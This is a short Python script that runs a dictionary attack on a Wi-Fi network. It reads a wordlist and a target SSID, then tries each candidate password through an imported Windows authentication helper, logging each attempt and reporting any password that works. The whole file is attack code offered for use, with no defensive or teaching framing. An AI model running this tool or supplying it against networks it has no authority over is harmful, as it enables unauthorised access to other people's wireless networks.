import subprocess
import sys
import os
import time
from Windows_auth_alg import windows_authenticate
from termcolor import colored

max_wait = 1
interval = 0.2

wordlist = input("wordlist file name: ")
ssid = input("network ssid/name: ")

with open(wordlist, "r", encoding="utf-8") as f:
    words = f.readlines()
    s = time.time()
    for word in words:
        password = word.strip()
        print(f"[ATTEMPT] PASS: {password}")
        if windows_authenticate(ssid, password):
            print(colored(f"[SUCCESSFUL] SSID's PASS: {password}", "green"))
            e = time.time()
            taken = e - s
            print(f"time taken: {taken=:.2f}")
            sys.exit(0)

print(colored("attack completed but no password found.", "red", attrs=["bold"]))
